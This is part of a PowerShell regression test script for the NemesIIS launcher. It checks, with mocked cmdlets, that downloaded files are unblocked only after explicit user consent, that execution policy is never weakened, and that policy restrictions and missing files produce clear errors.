    Assert-True ($commandLine.StartsWith('"%NEMESIIS_POWERSHELL%" ')) 'Launcher invokes the verified Windows PowerShell path'
    Assert-True ($launcherLines -contains 'if not exist "%NEMESIIS_POWERSHELL%" (') 'Missing Windows PowerShell produces an explicit launcher error'
    Assert-True ($launcherLines -contains "title NemesIIS v$script:NemesIISVersion launcher") 'Launcher title uses the current application version'
    if ($env:OS -eq 'Windows_NT') {
        $windowsPowerShell = Join-Path $env:SystemRoot 'System32\WindowsPowerShell\v1.0\powershell.exe'
        Assert-True (Test-Path -LiteralPath $windowsPowerShell -PathType Leaf) 'Windows PowerShell executable exists on the test machine'
    }
    Assert-True ($commandLine.Length -lt 8191) 'Launcher stays within Windows command-line length limit'
    $commandText = $commandLine.Substring($commandLine.IndexOf(' -Command "') + 11)
    $commandText = $commandText.Substring(0, $commandText.Length - 1)
    $launchTokens = $null; $launchErrors = $null
    $launchAst = [Management.Automation.Language.Parser]::ParseInput($commandText, [ref]$launchTokens, [ref]$launchErrors)
    Assert-Equal $launchErrors.Count 0 'Launcher PowerShell command parses'
    Assert-True ($commandText -notmatch 'Set-ExecutionPolicy|ExecutionPolicy\s+Bypass|ExecutionPolicy\s+Unrestricted') 'Launcher does not weaken execution policy'
    $launchFunctions = $launchAst.FindAll({
        param($node)
        $node -is [Management.Automation.Language.FunctionDefinitionAst] -and
            $node.Name -in @('Get-NemesIISDownloadedFiles', 'Invoke-NemesIISLauncher')
    }, $true)
    & {
        foreach ($definition in $launchFunctions) { . ([scriptblock]::Create($definition.Extent.Text)) }
        $fixture = Join-Path $temp 'launcher fixture (6)'
        [void](New-Item -ItemType Directory -Path $fixture)
        $marker = Join-Path $fixture 'launched.txt'
        $files = @('Start-NemesIIS.cmd', 'NemesIIS.UI.ps1', 'NemesIIS.Checks.ps1' |
            ForEach-Object { Join-Path $fixture $_ })
        'Fixture launcher' | Set-Content -LiteralPath $files[0]
        "Set-Content -LiteralPath '$marker' -Value 'launched'" | Set-Content -LiteralPath $files[1]
        'Fixture checks' | Set-Content -LiteralPath $files[2]
        $flags = @{}; foreach ($file in $files) { $flags[$file] = 3 }
        $unblocked = New-Object 'System.Collections.Generic.List[string]'
        $decision = 'No'; $policy = 'RemoteSigned'; $signatureStatus = 'NotSigned'
        function Get-ExecutionPolicy { $policy }
        function Get-AuthenticodeSignature { param($FilePath) [pscustomobject]@{ Status = $signatureStatus } }
        function Get-Item {
            param($LiteralPath, $Stream, $ErrorAction)
            [pscustomobject]@{ Stream = ':$DATA' }
            if ($flags[$LiteralPath] -ge 0) { [pscustomobject]@{ Stream = 'Zone.Identifier' } }
        }
        function Get-Content {
            param($LiteralPath, $Stream, [switch]$Raw, $ErrorAction)
            'ZoneId=' + $flags[$LiteralPath]
        }
        function Show-NemesIISLaunchPrompt {
            param($Message)
            $script:launchPromptMessage = $Message
            $script:launchPromptCount++
            $decision
        }
        function Unblock-File {
            param($LiteralPath, $ErrorAction)
            $unblocked.Add($LiteralPath); $flags[$LiteralPath] = -1
        }
        $script:launchPromptCount = 0; $script:launchPromptMessage = ''
        Invoke-NemesIISLauncher -Folder $fixture
        Assert-Equal $unblocked.Count 0 'Declining trust leaves all file flags intact'
        Assert-True (-not (Test-Path -LiteralPath $marker)) 'Declining trust does not run the app'
        $decision = 'Yes'
        Invoke-NemesIISLauncher -Folder $fixture
        Assert-Equal $unblocked.Count 3 'Approval unblocks only the three required downloaded files'
        foreach ($file in $files) {
            Assert-True ($unblocked.Contains($file)) 'Every unblocked file belongs to the approved runtime file list'
        }
        Assert-True (Test-Path -LiteralPath $marker) 'Approval launches the app after successful unblocking'
        Assert-True ($script:launchPromptMessage.Contains($files[2])) 'Consent identifies the exact checks file'
        Assert-True ($script:launchPromptMessage -match 'No cancels without changing') 'Consent explains cancellation'
        $countBefore = $script:launchPromptCount
        Invoke-NemesIISLauncher -Folder $fixture
        Assert-Equal $script:launchPromptCount $countBefore 'Approved copies do not prompt again'

        foreach ($file in $files) { $flags[$file] = 2 }
        Assert-Equal @(Get-NemesIISDownloadedFiles -Files $files).Count 0 'Local/intranet zone does not require downloaded-file consent'
        foreach ($file in $files) { $flags[$file] = 3 }
        foreach ($blockedPolicy in @('Restricted', 'AllSigned')) {
            $policy = $blockedPolicy
            $before = $unblocked.Count; $countBefore = $script:launchPromptCount
            $errorMessage = ''
            try { Invoke-NemesIISLauncher -Folder $fixture }
            catch { $errorMessage = $_.Exception.Message }
            Assert-True (-not [string]::IsNullOrWhiteSpace($errorMessage)) 'Policy restriction produces an explicit error'
            Assert-Equal $unblocked.Count $before 'Policy restrictions do not unblock files'
            Assert-Equal $script:launchPromptCount $countBefore 'Policy restrictions do not offer misleading trust approval'
        }
        $policy = 'RemoteSigned'
        Remove-Item -LiteralPath $files[2]
        $errorMessage = ''
        try { Invoke-NemesIISLauncher -Folder $fixture }
        catch { $errorMessage = $_.Exception.Message }
        Assert-True ($errorMessage.Contains($files[2])) 'Incomplete ZIP identifies the missing required file'
    }
    Write-Output 'PASS: Launcher consent, exact-file unblocking, cancellation, policy restrictions and missing files'
    Write-Output 'All regression checks passed. Live WPF/IIS/DISM/Kerberos validation requires Windows.'
}
finally {
    # Delete only this test's uniquely created fixture directory.
    Remove-Item -LiteralPath $temp -Recurse -Force
}
